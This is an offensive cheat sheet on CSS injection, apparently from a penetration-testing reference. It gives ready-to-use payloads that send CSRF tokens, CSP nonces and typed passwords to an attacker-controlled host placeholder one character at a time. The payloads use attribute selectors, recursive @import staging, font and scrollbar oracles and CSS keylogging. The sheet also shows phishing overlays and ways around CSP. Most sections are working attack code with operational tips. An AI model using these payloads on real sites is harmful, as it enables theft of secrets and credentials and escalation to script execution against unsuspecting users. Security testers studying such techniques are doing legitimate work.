# CSS Injection & Pure-CSS Exfiltration

You control CSS — a `style="…"` attribute, an injected `<style>`, a reflection
parsed as a stylesheet (RPO, `02` §8), or an attacker-supplied theme. **No
JavaScript executes**, yet CSS alone can exfiltrate hidden input values, CSRF
tokens, CSP nonces, and typed keystrokes, char-by-char, over HTTP(S). This is the
primary reason strict-CSP apps still leak.

Legend: `‹…›` placeholder · `▸` · `⚑` · `★`. Use your own `//‹host›`.
Primary sources: [xsleaks.dev CSS injection](https://xsleaks.dev/docs/attacks/css-injection/),
[Securitum research](https://research.securitum.com/), [HackTricks CSS injection](https://book.hacktricks.xyz/pentesting-web/xs-search/css-injection),
[Huli: CSS injection part 2](https://blog.huli.tw/2022/09/29/en/css-injection-2/).

---

## Confirm the CSS sink

Inject `}*{background:url(//‹host›/css-fire)}/*` (closes a prior rule, adds a
universal rule, opens a comment to eat trailing junk). A hit on `//‹host›` =
live CSS injection. Also test:
- `style="…"` attribute reflection (inline) — limited (no selectors; use `@import`
  rarely, mostly `background:url()` leak of a sibling is not possible inline).
- `<style>…</style>` reflection — full selector power (best case).
- reflection parsed as stylesheet via RPO (`02` §8) — full power under tight CSP.

⚑ **What you need to exfiltrate:** the ability to issue an attacker-URL request
from a matched rule (`background:url()`, `@import`, `@font-face src`, `cursor:url`,
`list-style-image`), and a CSP that permits that resource directive to your host
(or a same-origin channel — `03` §E). `style-src` almost never restricts the
*selectors*, which is why the oracle works even under CSP.

---

## 1. Attribute-selector char-by-char leak ★

The canonical technique. CSS attribute selectors test substrings of an element's
attribute; a match triggers a resource fetch that tells your server the char.

```css
input[name="csrf"][value^="a"]{background:url(//‹host›/leak?c=a)}
input[name="csrf"][value^="b"]{background:url(//‹host›/leak?c=b)}
/* …one rule per candidate char. The browser fetches exactly the matching one. */
```
Round 2 extends the known prefix:
```css
input[name="csrf"][value^="‹known›a"]{background:url(//‹host›/leak?c=‹known›a)}
```
▸ **Prefix (`^=`)** walks from the start; **suffix (`$=`)** from the end (`03` B2);
running both halves the number of rounds. `*=` (contains) and `~=`/`|=` help with
token formats.

⚑ Each round needs a **new stylesheet** (you learn one char, then re-inject the
next round). Automate with `@import` staging (§3) so the page re-pulls the next
stage itself — essential when you cannot re-inject per round (blind pages).

⚑ Leaks only **attribute values** that exist in the DOM (`value`, `data-*`,
`href`, `title`, hidden-input `value`). To read **text nodes** use the font
oracle (§4).

---

## 2. What you can actually read

- Hidden `<input type=hidden name=csrf value=…>` — CSRF tokens ★ (high impact).
- Any input's `value` (incl. a pre-filled email/account id).
- `<script nonce=…>` — the CSP nonce (§5) ★.
- `data-*` attributes carrying ids/secrets.
- `a[href]`, `img[src]`, `meta[content]` values.
- With font oracle (§4): rendered **text** (messages, tokens shown on screen).

⚑ You cannot read `HttpOnly` cookies (not in the DOM) or values not present in the
current DOM. CSS reads the DOM's *current* state only.

---

## 3. `@import` staging / recursive exfil ★

Host your attack CSS on `//‹host›`; the injected payload is just `@import`. After
each leaked char your server returns the next stage, so the page drives the whole
exfiltration with **one injection**.

```css
/* injected once into the page */
@import url(//‹host›/stage);
```
Your `//‹host›/stage` responds with rules for the current prefix; when a char
leaks (its `background:url(//‹host›/leak?c=…&next)` fires), serve the next stage.
⚑ Requires the page to *re-fetch* the import (or a long-lived page). Classic design:
the leak URL and a fresh `@import` to `/stage?known=‹known›` are in the same
response so each hit chains the next round. [Pepe Vila / Securitum recursive import].

---

## 4. Font / scrollbar width oracle (read text nodes) ★

Reads **rendered text**, which attribute selectors cannot. Two building blocks:

**Ligature + scrollbar:** load a custom font where a target bigram (e.g. "ab") is
an ultra-wide ligature. Set `white-space:nowrap` so matched text overflows and
produces a horizontal scrollbar; style the scrollbar with a `url()` that fires
only when the scrollbar appears — the overflow is the boolean.
```css
@font-face{font-family:leak;src:url(//‹host›/font-ab.woff);/* "ab" = huge ligature */}
#secret{font-family:leak;white-space:nowrap;overflow-x:auto}
#secret::-webkit-scrollbar{background:url(//‹host›/has-ab)}
```
[cgvwzq css-scrollbar-attack, Securitum]. Iterate ligatures to recover text
bigram-by-bigram.

**`unicode-range` presence oracle:** a `@font-face` restricted to a single
codepoint only loads its `src` when that char is actually rendered.
```css
@font-face{font-family:f;src:url(//‹host›/has-A);unicode-range:U+0041}
#secret{font-family:f}
```
[Masato Kinugawa, 2015]. ⚑ Chrome/Firefox don't fetch a font for a glyph not in
the text — that *is* the oracle.

**Built-in-font height oracle (CSP blocks external fonts):** pick two installed
fonts of different line-height; the height difference drives a sized background
image load as the boolean — no external font needed.

---

## 5. Reading the CSP nonce / hidden tokens via attribute selectors ★

If the nonce (or other secret) sits in a readable attribute, leak it char-by-char
and then **reuse it to inject a nonced `<script>`** → CSP bypass → XSS (hand the
script step to `../xss`). This is the highest-value CSS-exfil chain.

```css
script[nonce^="a"]{background:url(//‹host›/n?c=a)}
script[nonce^="b"]{background:url(//‹host›/n?c=b)}
```
⚑ Many engines **do not reflect the nonce as a readable attribute after parsing**
(it is moved to an internal slot / blanked) — test on the target. Where it is
readable, this converts a scriptless bug into script execution.

---

## 6. `:valid` / `:invalid` / state pseudo-class oracle

Leak form **state** (not the raw value) when values aren't in attributes:
```css
input[type=email]:valid{background:url(//‹host›/email-valid)}
input:checked{background:url(//‹host›/checked)}
input[value="‹guess›"]:focus{background:url(//‹host›/guess-hit)}   /* confirm a guessed value */
```
Useful to confirm guessed secrets or read checkbox/radio/validation state.

---

## 7. CSS keylogging

For frameworks/inputs that **mirror the typed value into the `value` attribute**
(e.g. some controlled React inputs reflect `value` to the attribute), a per-char
suffix selector fires on each keystroke:
```css
input#pw[value$="a"]{background:url(//‹host›/k?c=a)}
input#pw[value$="b"]{background:url(//‹host›/k?c=b)}
```
⚑ Standard HTML inputs do **not** update the `value` *attribute* on keystroke
(only the IDL property), so plain inputs aren't keyloggable this way — confirm the
framework reflects to the attribute before claiming keylogging. [LiveOverflow CSS
keylogger; note the caveat].

---

## 8. Content spoofing & overlay via CSS

Pure-CSS phishing without HTML injection:
```css
button#pay::after{content:" — verify at +1-555-‹attacker›"}
body::before{content:"Session expired — re-enter your password below";display:block;font-size:2em}
/* hide the real UI, show your injected form (pairs with 02 §2 A7) */
#realapp{display:none}
```

---

## 9. Bootstrapping CSS injection under CSP / without `<style>`

- **RPO / PRSSI** (`02` §8): make a reflecting page load as a stylesheet when
  inline `<style>` is blocked but a same-origin sheet is referenced relatively.
- **`@import` from an allowed host**: if `style-src` allows a CDN/self you can
  write to, `@import` your full attack from there.
- **Theme / "custom CSS" features**: profile themes, email templates, dashboard
  widgets — intended CSS input is a direct sink; test exfiltration there.

---

## Bypass / evasion (CSS family)

- **Exfil host blocked by `img-src`** → use `@font-face src` under `font-src`, or
  `@import` under `style-src`, or `connect-src` via a fetch-triggering sink; pick
  the directive the CSP permits (`03` §E3).
- **No external hosts at all** → same-origin store-then-read channel, or
  **timing**/resource-count oracles for boolean exfil (`03` B13).
- **`<style>` blocked** → RPO bootstrap (§9), inline `style=` (limited), or a theme
  feature.
- **Selectors neutralized** (rare `style-src` nonce on injected style) → you likely
  only have inline `style=`; fall back to overlay/spoofing (§8), not oracle.
- **Nonce not readable as attribute** (§5 caveat) → abandon the nonce-read chain;
  pivot to token/CSRF exfil (§1) which usually *is* a readable attribute.
- **Modern browser mitigations** → some engines rate-limit or restrict sequential
  background fetches; `@import` recursion and font oracles remain the robust paths.
  A 2026 Chrome CSS zero-day (CVE-2026-2441, per [SitePoint](https://www.sitepoint.com/zero-day-css-cve-2026-2441-security-vulnerability/))
  reportedly chained `@import` + attribute selectors — treat version-specific
  claims as unverified and test the actual target build.
